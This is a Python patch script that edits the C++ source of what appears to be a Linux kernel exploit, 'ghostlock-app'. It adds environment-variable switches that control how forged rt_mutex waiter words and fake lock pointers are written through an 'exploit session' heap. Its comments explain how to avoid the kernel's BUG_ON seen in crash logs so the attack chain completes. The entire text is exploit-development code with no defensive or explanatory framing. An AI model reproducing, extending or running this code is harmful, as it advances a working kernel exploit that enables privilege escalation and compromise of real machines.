p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

# 1) GLK_NO_LOCK: leave waiter->lock untouched (kernel's real pi_mutex).
start = s.find("                {9, ")
assert start > 0
end = s.find("\"lock\"},", start)
end = s.find(nl, end) + 1
new = nl.join([
    "                /* GLK_NO_LOCK leaves waiter->lock at the value the kernel",
    "                 * stored: the stale waiter is still linked in the *real*",
    "                 * lock's waiter tree, and rt_mutex_top_waiter() BUG_ONs when",
    "                 * a node found there disagrees about ->lock (that is exactly",
    "                 * rtmutex_common.h:64 in the pstore logs).  Keeping the real",
    "                 * lock also keeps raw_spin_trylock() and the owner check on",
    "                 * real memory, so the chain runs to completion. */",
    "                {9, std::getenv(\"GLK_NO_LOCK\") != nullptr",
    "                          ? 0ULL /* skip: see the filter below */",
    "                          : (arm_child && std::getenv(\"GLK_LOCK_PAGE0\") != nullptr)",
    "                                    ? static_cast<uint64_t>(",
    "                                              session::g_exploit_session.heap.current.fake_lock)",
    "                                    : (clean ? clean_lock_final",
    "                                             : (session::g_exploit_session.heap.current",
    "                                                        .fake_lock)),",
    "                 \"lock\"},",
])
s = s[:start] + new + s[end:]

# 2) honour GLK_NO_LOCK by skipping that word when stamping
old_loop = nl.join([
    "            for (size_t i = 0; i < std::size(words); i++) {",
    "                struct pselect_waiter_word *w = &words[i];",
])
assert old_loop in s
new_loop = nl.join([
    "            for (size_t i = 0; i < std::size(words); i++) {",
    "                struct pselect_waiter_word *w = &words[i];",
    "                if (std::getenv(\"GLK_NO_LOCK\") != nullptr && w->word == 9) {",
    "                    continue; /* keep the kernel's real pi_mutex */",
    "                }",
])
s = s.replace(old_loop, new_loop, 1)

# 3) GLK_PARENT_PAGE_OFF: page-relative parent for the arm
old_par = ("            const uint64_t child_parent =" + nl
           + "                    std::getenv(\"GLK_PARENT_RAW\") != nullptr")
assert old_par in s
new_par = ("            const uint64_t child_parent =" + nl
           + "                    std::getenv(\"GLK_PARENT_PAGE_OFF\") != nullptr" + nl
           + "                        ? static_cast<uint64_t>(" + nl
           + "                                  session::g_exploit_session.heap.current.base) +" + nl
           + "                                  env_off(\"GLK_PARENT_PAGE_OFF\", 0xE00ULL)" + nl
           + "                    : std::getenv(\"GLK_PARENT_RAW\") != nullptr")
s = s.replace(old_par, new_par, 1)

open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_NO_LOCK + GLK_PARENT_PAGE_OFF added")
